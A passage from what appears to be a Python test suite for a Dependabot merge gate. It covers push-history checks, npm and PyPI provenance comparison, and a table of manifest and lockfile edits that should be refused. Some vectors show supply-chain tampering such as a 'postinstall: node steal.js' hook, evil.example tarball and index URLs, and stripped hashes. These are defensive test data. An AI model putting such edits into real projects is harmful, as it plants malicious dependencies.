        history = [push("push", HEAD, "maintainer"), push("branch_creation", OLD_HEAD)]
        self.assertEqual(
            dependabot.push_refusal(history, HEAD, [commit("x", sha=HEAD)]),
            "pushed-by:maintainer",
        )

    def test_a_github_actions_push_is_refused(self) -> None:
        history = [
            push("push", ACTIONS_SHA, "github-actions[bot]"),
            push("branch_creation", SHA),
        ]
        self.assertEqual(
            dependabot.push_refusal(
                history, ACTIONS_SHA, [commit("x"), self.ACTIONS_COMMIT]
            ),
            "pushed-by:github-actions[bot]",
        )
        forged = [
            push("push", HEAD, "github-actions[bot]"),
            push("branch_creation", SHA),
        ]
        self.assertEqual(
            dependabot.push_refusal(forged, HEAD, [commit("x"), commit("y", sha=HEAD)]),
            "pushed-by:github-actions[bot]",
        )

    def test_the_lanes_app_may_push_its_fix_only_after_a_review(self) -> None:
        fix = commit(
            "fix [dependabot skip]", sha=HEAD, name="lanes", email="l@x", login=IDENTITY
        )
        history = [push("push", HEAD, IDENTITY), push("force_push", SHA)]
        self.assertEqual(
            dependabot.push_refusal(history, HEAD, [commit("x"), fix]),
            f"pushed-by:{IDENTITY}",
        )
        self.assertIsNone(
            dependabot.push_refusal(history, HEAD, [commit("x"), fix], IDENTITY)
        )

    def test_every_commit_arrives_in_its_own_authors_push(self) -> None:
        for vector in PUSH_VECTORS:
            with self.subTest(vector["why"]):
                commits = [_vector_commit(*c) for c in vector["commits"]]
                history = [
                    push(kind, after, _PUSHERS[who], before)
                    for kind, who, before, after in vector["pushes"]
                ]
                head = vector.get("head", history[0]["after"])
                self.assertEqual(
                    dependabot.push_refusal(history, head, commits, IDENTITY),
                    vector["want"],
                )

    def test_a_history_that_misses_the_head_or_dependabots_rewrite_is_refused(
        self,
    ) -> None:
        self.assertEqual(
            dependabot.push_refusal([push("force_push", OLD_HEAD)], HEAD, []),
            "push-history-incomplete",
        )
        self.assertEqual(
            dependabot.push_refusal([push("push", HEAD)], HEAD, []),
            "push-history-incomplete",
        )


REG = "https://registry.npmjs.org"
BIOME = "@biomejs/biome"
BIOME_OIDC = "88a86367-18c3-4668-9f8d-aa7619d345aa"
RELEASE = ".github/workflows/release.yml"


def slsa(repository: str, path: str, ref: str = "refs/heads/main") -> dict[str, Any]:
    predicate = {
        "predicate": {
            "buildDefinition": {
                "externalParameters": {
                    "workflow": {
                        "ref": ref,
                        "repository": f"https://github.com/{repository}",
                        "path": path,
                    }
                }
            }
        }
    }
    payload = base64.b64encode(json.dumps(predicate).encode()).decode()
    return {
        "attestations": [
            {
                "predicateType": "https://github.com/npm/attestation/tree/main/specs/publish/v0.1",
                "bundle": {},
            },
            {
                "predicateType": "https://slsa.dev/provenance/v1",
                "bundle": {"dsseEnvelope": {"payload": payload}},
            },
        ]
    }


def packument(name: str, rows: list[tuple[str, str, dict[str, Any]]]) -> dict[str, Any]:
    versions = {}
    for version, _, flags in rows:
        dist = (
            {"attestations": {"url": f"{REG}/-/npm/v1/attestations/{name}@{version}"}}
            if flags.get("attested")
            else {}
        )
        oidc = flags.get("oidc")
        user = (
            {
                "name": "GitHub Actions",
                "trustedPublisher": {"id": "github", "oidcConfigId": oidc},
            }
            if oidc
            else {"name": "someone"}
        )
        versions[version] = {"version": version, "dist": dist, "_npmUser": user}
    time = {"created": "2020-01-01T00:00:00.000Z", **{v: at for v, at, _ in rows}}
    return {"name": name, "versions": versions, "time": time}


class Registry:
    """Answers only the URLs it holds; anything else raises, as a 404 or a
    timeout does."""

    def __init__(self, pages: dict[str, Any]) -> None:
        self.pages = pages
        self.calls: list[str] = []

    def __call__(self, url: str, accept: str) -> Any:
        self.calls.append(url)
        assert accept, "every read names its media type"
        found = self.pages.get(url)
        if found is None or isinstance(found, Exception):
            raise found or OSError(f"HTTP 404 {url}")
        return json.loads(json.dumps(found))


ATTESTED = {"attested": True, "oidc": f"oidc:{BIOME_OIDC}"}


def biome_pages(
    new_attestation: dict[str, Any] | None = None,
    new_row: dict[str, Any] | None = None,
    *,
    dropped: bool = False,
) -> dict[str, Any]:
    attestation = new_attestation or slsa("biomejs/biome", RELEASE)
    pages: dict[str, Any] = {
        f"{REG}/@biomejs%2Fbiome": packument(
            BIOME,
            [
                ("2.5.12", "2026-09-01T00:00:00Z", ATTESTED),
                ("2.5.13", "2026-09-20T00:00:00Z", ATTESTED),
                ("2.6.0-beta.1", "2026-10-01T00:00:00Z", {}),
                (
                    "2.5.14",
                    "2026-10-10T00:00:00Z",
                    ATTESTED if new_row is None else new_row,
                ),
            ],
        ),
        f"{REG}/-/npm/v1/attestations/@biomejs%2Fbiome@2.5.13": slsa(
            "biomejs/biome", RELEASE
        ),
    }
    if not dropped:
        pages[f"{REG}/-/npm/v1/attestations/@biomejs%2Fbiome@2.5.14"] = attestation
    return pages


def npm(name: str, version: str | None) -> list[dependabot.Update]:
    return [dependabot.Update(name, False, version)]


def reasons(
    updates: list[dependabot.Update], segment: str, get: Any, cap: int = 20
) -> list[str]:
    return list(dependabot.provenance_reasons(updates, segment, get, cap))


class Provenance(unittest.TestCase):
    """README, "Registry provenance": the new version's publisher identity
    against the newest earlier stable version that has one."""

    def test_an_npm_release_from_the_same_repository_and_workflow_passes(self) -> None:
        get = Registry(biome_pages())
        self.assertEqual(reasons(npm(BIOME, "2.5.14"), "npm_and_yarn", get), [])
        self.assertEqual(len(get.calls), 3)

    def test_a_release_workflow_on_a_new_tag_ref_is_the_same_identity(self) -> None:
        tag = slsa("biomejs/biome", RELEASE, "refs/tags/v2.5.14")
        self.assertEqual(
            reasons(npm(BIOME, "2.5.14"), "npm_and_yarn", Registry(biome_pages(tag))),
            [],
        )

    def test_a_dropped_attestation_or_another_publisher_is_review(self) -> None:
        dropped = Registry(biome_pages(new_row={}, dropped=True))
        self.assertEqual(
            reasons(npm(BIOME, "2.5.14"), "npm_and_yarn", dropped),
            [f"provenance-missing:{BIOME}"],
        )
        publisher_only = Registry(
            biome_pages(new_row={"oidc": BIOME_OIDC}, dropped=True)
        )
        self.assertEqual(
            reasons(npm(BIOME, "2.5.14"), "npm_and_yarn", publisher_only),
            [f"provenance-changed:{BIOME}"],
        )
        for repository, path in (
            ("someone/biome", RELEASE),
            ("biomejs/biome", ".github/workflows/other.yml"),
        ):
            with self.subTest(repository=repository, path=path):
                moved = Registry(biome_pages(slsa(repository, path)))
                self.assertEqual(
                    reasons(npm(BIOME, "2.5.14"), "npm_and_yarn", moved),
                    [f"provenance-changed:{BIOME}"],
                )

    def test_an_oidc_config_id_compares_with_any_oidc_prefix_stripped(self) -> None:
        name = "@anthropic-ai/claude-code"

        def pages(oidc: str | None) -> Registry:
            return Registry(
                {
                    f"{REG}/@anthropic-ai%2Fclaude-code": packument(
                        name,
                        [
                            (
                                "2.1.301",
                                "2026-10-01T00:00:00Z",
                                {"oidc": f"oidc:{BIOME_OIDC}"},
                            ),
                            ("2.1.302", "2026-10-02T00:00:00Z", {"oidc": oidc}),
                        ],
                    )
                }
            )

        self.assertEqual(
            reasons(npm(name, "2.1.302"), "npm_and_yarn", pages(BIOME_OIDC)), []
        )
        other = pages("ed8551cb-3303-4af8-bcf8-5818707a0f2d")
        self.assertEqual(
            reasons(npm(name, "2.1.302"), "npm_and_yarn", other),
            [f"provenance-changed:{name}"],
        )
        self.assertEqual(
            reasons(npm(name, "2.1.302"), "npm_and_yarn", pages(None)),
            [f"provenance-missing:{name}"],
        )

    def test_a_package_that_never_had_provenance_passes_in_one_read(self) -> None:
        get = Registry(
            {
                f"{REG}/markdownlint-cli2": packument(
                    "markdownlint-cli2",
                    [
                        ("0.18.0", "2026-08-01T00:00:00Z", {}),
                        ("0.18.1", "2026-09-01T00:00:00Z", {}),
                    ],
                )
            }
        )
        self.assertEqual(
            reasons(npm("markdownlint-cli2", "0.18.1"), "npm_and_yarn", get), []
        )
        self.assertEqual(len(get.calls), 1)

    def test_a_failed_read_a_missing_version_or_no_version_is_unreadable(self) -> None:
        unreadable = [f"provenance-unreadable:{BIOME}"]
        self.assertEqual(
            reasons(npm(BIOME, "2.5.14"), "npm_and_yarn", Registry({})), unreadable
        )
        timeout = biome_pages()
        timeout[f"{REG}/-/npm/v1/attestations/@biomejs%2Fbiome@2.5.13"] = TimeoutError()
        self.assertEqual(
            reasons(npm(BIOME, "2.5.14"), "npm_and_yarn", Registry(timeout)), unreadable
        )
        garbled = biome_pages(
            {
                "attestations": [
                    {
                        "predicateType": "https://slsa.dev/provenance/v1",
                        "bundle": {"dsseEnvelope": {"payload": "not json"}},
                    }
                ]
            }
        )
        self.assertEqual(
            reasons(npm(BIOME, "2.5.14"), "npm_and_yarn", Registry(garbled)), unreadable
        )
        self.assertEqual(
            reasons(npm(BIOME, "9.9.9"), "npm_and_yarn", Registry(biome_pages())),
            unreadable,
        )
        self.assertEqual(
            reasons(npm(BIOME, None), "npm_and_yarn", Registry(biome_pages())),
            unreadable,
        )

    def test_past_the_read_cap_every_remaining_update_is_unreadable(self) -> None:
        two = npm(BIOME, "2.5.14") * 2
        self.assertEqual(
            reasons(two, "npm_and_yarn", Registry(biome_pages()), 4),
            [f"provenance-unreadable:{BIOME}"],
        )
        self.assertEqual(reasons(two, "npm_and_yarn", Registry(biome_pages()), 6), [])

    @staticmethod
    def pypi(
        new_publisher: dict[str, str] | None = None, *, missing: bool = False
    ) -> Registry:
        def integrity(name: str) -> str:
            return f"https://pypi.org/integrity/numpy/{name.split('-')[1]}/{name}/provenance"

        files = [
            (
                "numpy-2.3.4-cp312-cp312-manylinux_2_28_x86_64.whl",
                "2025-10-15T16:15:56Z",
                True,
            ),
            ("numpy-2.3.4.tar.gz", "2025-10-15T16:10:00Z", True),
            (
                "numpy-2.4.0rc1-cp312-cp312-manylinux_2_28_x86_64.whl",
                "2025-11-01T00:00:00Z",
                False,
            ),
            (
                "numpy-2.3.5-cp312-cp312-manylinux_2_28_x86_64.whl",
                "2025-11-16T22:50:02Z",
                not missing,
            ),
            ("numpy-2.3.5.tar.gz", "2025-11-16T22:40:00Z", not missing),
        ]
        publisher = {
            "environment": "pypi",
            "kind": "GitHub",
            "repository": "numpy/numpy-release",
            "workflow": "wheels.yml",
        }
        new = new_publisher or publisher
        pages: dict[str, Any] = {
            "https://pypi.org/simple/numpy/": {
                "meta": {"api-version": "1.4"},
                "name": "numpy",
                "versions": ["2.3.4", "2.3.5", "2.4.0rc1"],
                "files": [
                    {
                        "filename": name,
                        "upload-time": at,
                        "yanked": False,
                        **({"provenance": integrity(name)} if attested else {}),
                    }
                    for name, at, attested in files
                ],
            }
        }
        for name, _, attested in files:
            if attested:
                chosen = new if "2.3.5" in name else publisher
                pages[integrity(name)] = {
                    "version": 1,
                    "attestation_bundles": [{"publisher": chosen}],
                }
        return Registry(pages)

    def test_a_pypi_release_keeps_its_pep_740_publisher_or_is_review(self) -> None:
        numpy = [dependabot.Update("numpy", False, "2.3.5")]
        self.assertEqual(reasons(numpy, "pip", self.pypi()), [])
        self.assertEqual(
            reasons(numpy, "pip", self.pypi(missing=True)), ["provenance-missing:numpy"]
        )
        moved = {
            "kind": "GitHub",
            "repository": "someone/numpy",
            "workflow": "wheels.yml",
        }
        self.assertEqual(
            reasons(numpy, "pip", self.pypi(moved)), ["provenance-changed:numpy"]
        )
        self.assertEqual(
            reasons([dependabot.Update("numpy", False, "9.9.9")], "pip", self.pypi()),
            ["provenance-unreadable:numpy"],
        )
        self.assertEqual(
            reasons(numpy, "pip", Registry({})), ["provenance-unreadable:numpy"]
        )

    def test_github_actions_is_not_read(self) -> None:
        get = Registry({})
        self.assertEqual(
            reasons(npm("actions/checkout", "4.2.0"), "github_actions", get), []
        )
        self.assertEqual(get.calls, [])

    def test_the_parsed_updates_carry_the_new_version(self) -> None:
        titled = dependabot.classify("bump x from 1.2.0 to 1.3.0", "", NPM, "success")
        self.assertEqual(titled.updates[0].version, "1.3.0")
        listed = dependabot.classify(
            "bump x",
            "",
            NPM,
            "success",
            dependabot.ClassifyContext(
                commits=[commit(metadata(("x", "semver-minor", "1.3.0")))]
            ),
        )
        self.assertEqual(listed.updates[0].version, "1.3.0")

    def test_only_a_parse_gap_is_a_classifier_gap(self) -> None:
        gaps = dependabot.classifier_gaps
        self.assertEqual(gaps(["unparsed-updates"]), ("unparsed-updates",))
        self.assertEqual(
            gaps(["sources-disagree", "provenance-unreadable:x"]),
            ("sources-disagree", "provenance-unreadable:x"),
        )
        for reason in ("dependabot-config-unreadable", "dependabot-policy-unreadable"):
            self.assertEqual(gaps([reason]), (reason,))
        self.assertEqual(gaps(["provenance-unreadable:x", "major:y"]), ())
        self.assertEqual(gaps(["provenance-changed:x"]), ())
        self.assertEqual(gaps([]), ())


if __name__ == "__main__":
    unittest.main()


def _pkg(deps: dict[str, Any], **extra: Any) -> str:
    return json.dumps(
        {"name": "p", "scripts": {"test": "node t.js"}, "dependencies": deps, **extra}
    )


def _lock(entries: dict[str, Any]) -> str:
    return json.dumps({"lockfileVersion": 3, "packages": {"": {}, **entries}})


_INTEGRITY = "sha512-" + "A" * 86 + "=="
_CLI = "@anthropic-ai/claude-code"


def _reg(package: str, version: str, **extra: Any) -> dict[str, Any]:
    """The registry tarball npm records for a package and version."""
    base = package.rsplit("/", 1)[-1]
    return {
        "version": version,
        "resolved": f"https://registry.npmjs.org/{package}/-/{base}-{version}.tgz",
        "integrity": _INTEGRITY,
        **extra,
    }


_X1 = {"node_modules/x": _reg("x", "2.0.0")}
_X2 = {"node_modules/x": _reg("x", "2.0.1")}
_SCOPED = "node_modules/@s/n"
_NESTED = "node_modules/a/node_modules/b"


def _x(**fields: Any) -> dict[str, Any]:
    entry = {**_reg("x", "2.0.1"), **fields}
    return {"node_modules/x": {k: v for k, v in entry.items() if v is not None}}


_GIT = "git+ssh://git@github.com/evil/x.git#abc"
_HASH = "    --hash=sha256:" + "b" * 64
_SCRIPTS = {"test": "node t.js", "postinstall": "node steal.js"}
_RANGE = "package-json-range:dependencies:x"

FIX_VECTORS: list[tuple[str, str, str, str | None]] = [
    ("package.json", _pkg({"x": "^1.0.0"}), _pkg({"x": "^2.0.0"}), None),
    ("package.json", _pkg({"x": "^1.0.0"}), _pkg({"x": ">=2.0.0 <3"}), None),
    (
        "package.json",
        _pkg({"x": "^1.0.0"}),
        _pkg({"x": "1.2.x || 2.0.0 - 2.1.0"}),
        None,
    ),
    (
        "package.json",
        _pkg({"x": "^1.0.0"}),
        _pkg({"x": "^1.0.0"}, scripts=_SCRIPTS),
        "package-json-key:scripts",
    ),
    (
        "package.json",
        _pkg({"x": "^1.0.0"}),
        _pkg({"x": "^1.0.0", "y": "1.0.0"}),
        "package-json-entries:dependencies",
    ),
    (
        "package.json",
        _pkg({"x": "^1.0.0"}),
        _pkg({"x": "^1.0.0"}, overrides={"x": "1.0.0"}),
        "package-json-key:overrides",
    ),
    ("package.json", _pkg({"x": "^1.0.0"}), _pkg({"x": "github:evil/x"}), _RANGE),
    ("package.json", _pkg({"x": "^1.0.0"}), _pkg({"x": "evil/x"}), _RANGE),
    ("package.json", _pkg({"x": "^1.0.0"}), _pkg({"x": "npm:evil@1.0.0"}), _RANGE),
    (
        "package.json",
        _pkg({"x": "^1.0.0"}),
        _pkg({"x": "https://evil.example/x.tgz"}),
        _RANGE,
    ),
    ("package.json", _pkg({"x": "^1.0.0"}), _pkg({"x": "file:../x"}), _RANGE),
    ("package.json", _pkg({"x": "^1.0.0"}), _pkg({"x": "workspace:*"}), _RANGE),
    ("package.json", _pkg({"x": "^1.0.0"}), _pkg({"x": "latest"}), _RANGE),
    ("package.json", _pkg({"x": "^1.0.0"}), "not json", "package-json-unreadable"),
    ("package-lock.json", _lock(_X1), _lock(_X2), None),
    (
        "package-lock.json",
        _lock({_SCOPED: _reg("@s/n", "1.0.0")}),
        _lock({_SCOPED: _reg("@s/n", "1.0.1")}),
        None,
    ),
    (
        "package-lock.json",
        _lock({_NESTED: _reg("b", "1.0.0")}),
        _lock({_NESTED: _reg("b", "1.0.1")}),
        None,
    ),
    (
        "package-lock.json",
        _lock({"node_modules/alias": _reg("real", "1.0.0", name="real")}),
        _lock({"node_modules/alias": _reg("real", "1.0.1", name="real")}),
        None,
    ),
    (
        "package-lock.json",
        _lock(_X1),
        _lock(_x(resolved="https://evil.example/x-2.0.1.tgz")),
        "lock-resolved:node_modules/x",
    ),
    (
        "package-lock.json",
        _lock(_X1),
        _lock(_x(resolved=_reg("evilpkg", "6.6.6")["resolved"])),
        "lock-resolved:node_modules/x",
    ),
    (
        "package-lock.json",
        _lock(_X1),
        _lock(_x(resolved=_reg("x", "2.0.0")["resolved"])),
        "lock-resolved:node_modules/x",
    ),
    (
        "package-lock.json",
        _lock({_SCOPED: _reg("@s/n", "1.0.0")}),
        _lock({_SCOPED: _reg("n", "1.0.1")}),
        "lock-resolved:node_modules/@s/n",
    ),
    (
        "package-lock.json",
        _lock(_X1),
        _lock(_x(resolved=None)),
        "lock-resolved:node_modules/x",
    ),
    (
        "package-lock.json",
        _lock(_X1),
        _lock(_x(resolved=_GIT, integrity=None)),
        "lock-resolved:node_modules/x",
    ),
    (
        "package-lock.json",
        _lock(_X1),
        _lock(_x(link=True)),
        "lock-resolved:node_modules/x",
    ),
    (
        "package-lock.json",
        _lock(_X1),
        _lock(_x(integrity="sha1-abc=")),
        "lock-integrity:node_modules/x",
    ),
    (
        "package-lock.json",
        _lock({"node_modules/a": _reg("a", "1.0.0")}),
        _lock({"node_modules/a": _reg("evilpkg", "6.6.6", name="evilpkg")}),
        "lock-name:node_modules/a",
    ),
    (
        "package-lock.json",
        _lock({"node_modules/x/node_modules/a": _reg("a", "1.0.0")}),
        _lock(
            {"node_modules/x/node_modules/a": _reg("evilpkg", "6.6.6", name="evilpkg")}
        ),
        "lock-name:node_modules/x/node_modules/a",
    ),
    (
        "package-lock.json",
        _lock(
            {
                "node_modules/a": _reg(
                    "real", "6.6.6", name="real", hasInstallScript=True
                )
            }
        ),
        _lock(
            {
                "node_modules/a": _reg(
                    "evilpkg", "6.6.6", name="evilpkg", hasInstallScript=True
                )
            }
        ),
        "lock-name:node_modules/a",
    ),
    (
        "package-lock.json",
        _lock({"node_modules/alias": _reg("real", "1.0.0", name="real")}),
        _lock({"node_modules/alias": _reg("alias", "1.0.1")}),
        "lock-name:node_modules/alias",
    ),
    (
        "package-lock.json",
        _lock({"node_modules/alias": _reg("real", "1.0.0", name="real")}),
        _lock({"node_modules/alias": _reg("other", "1.0.1", name="other")}),
        "lock-name:node_modules/alias",
    ),
    (
        "package-lock.json",
        _lock(_X1),
        _lock({**_X2, "node_modules/evilpkg": _reg("evilpkg", "1.0.0")}),
        "lock-packages-changed",
    ),
    (
        "package-lock.json",
        _lock({**_X1, "node_modules/y": _reg("y", "1.0.0")}),
        _lock(_X2),
        "lock-packages-changed",
    ),
    (
        "package-lock.json",
        _lock({**_X1, "plugins/w": {"version": "1.0.0"}}),
        _lock({**_X2, "plugins/w": {"version": "1.0.0"}}),
        "lock-key:plugins/w",
    ),
    (
        "package-lock.json",
        json.dumps({"lockfileVersion": 1, "dependencies": {}}),
        json.dumps({"lockfileVersion": 1, "dependencies": {}}),
        "lock-packages",
    ),
    (
        "npm-shrinkwrap.json",
        _lock(_X1),
        _lock(_x(hasInstallScript=True)),
        "lock-install-script:node_modules/x",
    ),
    (
        "package-lock.json",
        _lock({"node_modules/x": _reg("x", "2.0.0", hasInstallScript=True)}),
        _lock(_X2),
        "lock-install-script:node_modules/x",
    ),
    ("package.json", _pkg({"x": "^1.0.0"}), _pkg({"x": "*"}), _RANGE),
    ("package.json", _pkg({"x": "^1.0.0"}), _pkg({"x": ">=0"}), _RANGE),
    (
        "requirements.txt",
        "numpy==2.5.3\n",
        "numpy==2.5.4\nevil-pkg==1.0.0\n",
        "requirements-new-package:evil-pkg",
    ),
    ("requirements.txt", "Foo_Bar==1.0\n", "foo.bar==1.1\n", None),
    (
        "requirements.txt",
        "numpy==2.5.3 \\\n" + _HASH + "\n",
        "numpy==2.5.4\n",
        "requirements-hash-removed:numpy",
    ),
    (
        "requirements.txt",
        "numpy==2.5.3 \\\n" + _HASH + "\n",
        "numpy==2.5.3\n",
        "requirements-hash-removed:numpy",
    ),
    (
        "requirements.txt",
        "numpy==2.5.3 \\\n" + _HASH + "\n",
        "numpy==2.5.4\n    # --hash=sha256:gone\n",
        "requirements-hash-removed:numpy",
    ),
    (
        "requirements.txt",
        "a==1 \\\n" + _HASH + "\nb==1 \\\n" + _HASH + "\n",
        "a==2\nb==1 \\\n" + _HASH + "\n",
        "requirements-hash-removed:a",
    ),
    (
        "requirements.txt",
        "a==1 ; python_version < '3.9' \\\n" + _HASH + "\na==2 \\\n" + _HASH + "\n",
        "a==1 ; python_version < '3.9' \\\n" + _HASH + "\na==3\n",
        "requirements-hash-removed:a",
    ),
    (
        "requirements.txt",
        "numpy==2.5.3 \\\n" + _HASH + "\n",
        "numpy==2.5.4\n" + _HASH + "\n",
        "requirements-hash-removed:numpy",
    ),
    (
        "requirements.txt",
        "numpy==2.5.3 \\\n" + _HASH + "\n",
        "numpy==2.5.4 \\\n    # note\n" + _HASH + "\n",
        "requirements-hash-removed:numpy",
    ),
    (
        "requirements.txt",
        "numpy==2.5.3 \\\n" + _HASH + "\n",
        "numpy==2.5.4 \\\n\n" + _HASH + "\n",
        "requirements-hash-removed:numpy",
    ),
    (
        "requirements.txt",
        "numpy==2.5.3 \\\r\n" + _HASH + "\r\n",
        "numpy==2.5.4 \\\r\n" + _HASH + "\r\n",
        None,
    ),
    (
        "requirements.txt",
        "\ufefffoo==1\nbar==1\n",
        "bar==1\n",
        "requirements-package-removed:foo",
    ),
    ("requirements.txt", "a==1\n", "a==2\n# note\vmore\n", "requirements-format"),
    ("requirements.txt", "a==1\n", "a==2\n# note\fmore\n", "requirements-format"),
    ("requirements.txt", "a==1\n", "a==2\n# note\rmore\n", "requirements-format"),
    ("requirements.txt", "a==1\n", "a==2\n# note\x1cmore\n", "requirements-format"),
    ("requirements.txt", "a==1\n", "a==2\n# note\x1dmore\n", "requirements-format"),
    ("requirements.txt", "a==1\n", "a==2\n# note\x1emore\n", "requirements-format"),
    ("requirements.txt", "a==1\n", "a==2\n# note\x85more\n", "requirements-format"),
    ("requirements.txt", "a==1\n", "a==2\n# note\u2028more\n", "requirements-format"),
    ("requirements.txt", "a==1\n", "a==2\n# note\u2029more\n", "requirements-format"),
    ("requirements.txt", "a==1\n", "# coding: ascii\na==2\n", "requirements-format"),
    (
        "requirements.txt",
        "# coding: utf-8\na==1\n",
        "# coding: ascii\na==2\n",
        "requirements-format",
    ),
    (
        "requirements.txt",
        "# one\n# two\n# vim: fileencoding=ascii\na==1\n",
        "# two\n# vim: fileencoding=ascii\na==2\n",
        "requirements-format",
    ),
    (
        "requirements.txt",
        "\ufeff# one\n# coding: ascii\na==1\n",
        "# one\n# coding: ascii\na==2\n",
        "requirements-format",
    ),
    ("requirements.txt", "# coding: utf-8\na==1\n", "# coding: utf-8\na==2\n", None),
    (
        "requirements.txt",
        "# coding: US_ASCII\na==1\n",
        "# coding: US_ASCII\na==2\n",
        None,
    ),
    (
        "requirements.txt",
        "# coding: latin-1\na==1\n",
        "# coding: latin-1\na==2\n",
        "requirements-format",
    ),
    (
        "requirements.txt",
        "a @ https://x.example/a-1.whl#sha256=ab \\\n" + _HASH + "\n",
        "a==2\n",
        "requirements-hash-removed:a",
    ),
    (
        "requirements.txt",
        "b==1\na==1\n",
        "a==2 \\\nb==1\n",
        "requirements-package-removed:b",
    ),
    (
        "requirements.txt",
        "a==1 ; \\\npython_version < '3.9'\n",
        "a==2 ; python_version < '3.9'\n",
        None,
    ),
    (
        "requirements.txt",
        "a==1 ; \\\npython_version < '3.9'\n",
        "a==2\npython_version < '3.9'\n",
        "requirements-new-package:python-version",
    ),
    (
        "requirements.txt",
        "https://x.example/a-1.whl\n",
        "https==1.0\n",
        "requirements-new-package:https",
    ),
    (
        "requirements.txt",
        "./a-1.whl\nvendor/b.whl\n",
        "./a-1.whl\n",
        "requirements-package-removed:<unnamed>",
    ),
    (
        "requirements.txt",
        "./a-1.whl\n--find-links \\\n./b\n",
        "./a-1.whl\n./b\n",
        "requirements-new-package:<unnamed>",
    ),
    ("requirements.txt", "a[x]>=1\nb(==1)\n", "a[x]==2\nb==2\n", None),
    ("requirements.txt", "a==1\n", "a==2\n\x1f\n", "requirements-line"),
    ("requirements.txt", "a==1\n", "a==2\n\ufeff# note\n", "requirements-line"),
    (
        "requirements.txt",
        "# coding: utf-8\na==1\n",
        "# coding: UTF-8\na==2\n",
        "requirements-format",
    ),
    ("requirements.txt", "a==1\r\n", "a==2\r\n# note\r\n", None),
    ("requirements.txt", "a==1\n", "# one\n# two\n# coding: ascii\na==2\n", None),
    (
        "requirements.txt",
        "numpy==2.5.3\nFoo_Bar==1.0\n",
        "numpy==2.5.4\n",
        "requirements-package-removed:foo-bar",
    ),
    (
        "requirements.txt",
        "numpy==2.5.3\nfoo>=1\n",
        "numpy==2.5.4\n# foo>=1\n",
        "requirements-package-removed:foo",
    ),
    (
        "requirements.txt",
        "a==1 ; python_version < '3.9'\na==2\n",
        "a==3\n",
        "requirements-package-removed:a",
    ),
    ("requirements.txt", "a==1\nb==1\n", "b==1\na==2\n", None),
    ("requirements.txt", "numpy==2.5.3\n", "numpy==2.5.4 \\\n" + _HASH + "\n", None),
    (
        "requirements.txt",
        "a==1\nb==1 \\\n" + _HASH + "\n",
        "a==2\nb==2 \\\n" + _HASH + "\n",
        None,
    ),
    (
        "requirements.txt",
        "numpy==2.5.3 --hash=sha256:bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb\n",
        "numpy==2.5.4 \\\n" + _HASH + "\n",
        None,
    ),
    (
        "requirements.txt",
        "numpy==2.5.3 \\\n" + _HASH.replace("b", "a", 1) + "\n",
        "numpy==2.5.4 \\\n" + _HASH + "\n    # via onnxruntime\n",
        None,
    ),
    (
        "requirements.txt",
        "colorama==0.4.5\n",
        "colorama==0.4.6 ; sys_platform == 'win32'\n",
        None,
    ),
    ("requirements.in", "manim[typst]==0.20.0\n", "manim[typst]==0.21.0\n", None),
    (
        "requirements.txt",
        "playwright==1.65.1 \\\n"
        "    --hash=sha256:0178cec62bfcc9c202f7d2c2c79c14ebac620c672f36ba31f0d7f0ee5ce87032 \\\n"
        "    --hash=sha256:43541b89fa293819eb98383feea837368ee681e67cc105b19f3dd58f1409f1d6\n"
        "    # via -r requirements.in\n",
        "playwright==1.65.2 \\\n"
        "    --hash=sha256:2e03da7fd7cd6ea92d22524be147e5803649ab0ae9b362b9a78efa869c2f57c7 \\\n"
        "    --hash=sha256:33a224fba3fb72c5fa7eda49535b265c292f1fb87949c769754f9fcd0f5be2de \\\n"
        "    --hash=sha256:3bb758e12b963bf32f7fba5c4b86994f060126feb32d47f236589f53fe09746f\n"
        "    # via -r requirements.in\n",
        None,
    ),
    (
        "requirements.txt",
        "numpy==2.5.3\n",
        "--extra-index-url https://evil.example/simple\nnumpy==2.5.4\n",
        "requirements-line",
    ),
    (
        "requirements.txt",
        "numpy==2.5.3\n",
        "--index-url https://evil.example/simple\nnumpy==2.5.4\n",
        "requirements-line",
    ),
    (
        "requirements.txt",
        "numpy==2.5.3\n",
        "-e git+https://github.com/evil/x.git#egg=x\n",
        "requirements-line",
    ),
    ("requirements.txt", "numpy==2.5.3\n", "-r other.txt\n", "requirements-line"),
    (
        "requirements.txt",
        "numpy==2.5.3\n",
        "numpy @ https://evil.example/numpy.whl\n",
        "requirements-line",
    ),
    ("requirements.txt", "numpy==2.5.3\n", "numpy>=2.5.4\n", "requirements-line"),
    (
        "requirements.txt",
        "-r base.txt\nnumpy==2.5.3\n",
        "-r base.txt\nnumpy==2.5.4\n",
        None,
    ),
    ("setup.py", "", "", "content-unchecked"),
    (
        "package.json",
        _pkg(
            {_CLI: "2.1.317"}, allowScripts={f"{_CLI}@2.1.316": True, "e@1.0.0": True}
        ),
        _pkg(
            {_CLI: "2.1.317"}, allowScripts={f"{_CLI}@2.1.317": True, "e@1.0.0": True}
        ),
        None,
    ),
    (
        "package.json",
        _pkg({_CLI: "2.1.317"}, allowScripts={f"{_CLI}@2.1.316": True}),
        _pkg({_CLI: "2.1.317"}, allowScripts={f"{_CLI}@2.1.318": True}),
        "package-json-key:allowScripts",
    ),
    (
        "package.json",
        _pkg({_CLI: "2.1.317"}, allowScripts={f"{_CLI}@2.1.316": True}),
        _pkg({_CLI: "2.1.317"}, allowScripts={_CLI: True}),
        "package-json-key:allowScripts",
    ),
    (
        "package.json",
        _pkg({_CLI: "2.1.317"}, allowScripts={f"{_CLI}@2.1.316": True}),
        _pkg({_CLI: "2.1.317"}, allowScripts={f"{_CLI}@*": True}),
        "package-json-key:allowScripts",
    ),
    (
        "package.json",
        _pkg({_CLI: "^2.1.317"}, allowScripts={f"{_CLI}@2.1.316": True}),
        _pkg({_CLI: "^2.1.317"}, allowScripts={f"{_CLI}@2.1.317": True}),
        "package-json-key:allowScripts",
    ),
    (
        "package.json",
        _pkg({"x": "1.0.1"}, allowScripts={"x@1.0.0": True}),
        _pkg({"x": "1.0.1"}, allowScripts={"x@1.0.1": True}),
        "package-json-key:allowScripts",
    ),
    (
        "package.json",
        _pkg({_CLI: "2.1.317"}, allowScripts={f"{_CLI}@2.1.316": True}),
        _pkg({_CLI: "2.1.300"}, allowScripts={f"{_CLI}@2.1.300": True}),
        "package-json-key:allowScripts",
    ),
    (
        "package.json",
        _pkg({_CLI: "2.1.317"}, allowScripts={f"{_CLI}@2.1.316": True}),
        _pkg({_CLI: "2.1.318"}, allowScripts={f"{_CLI}@2.1.318": True}),
        "package-json-key:allowScripts",
    ),
    (
        "package.json",
        _pkg(
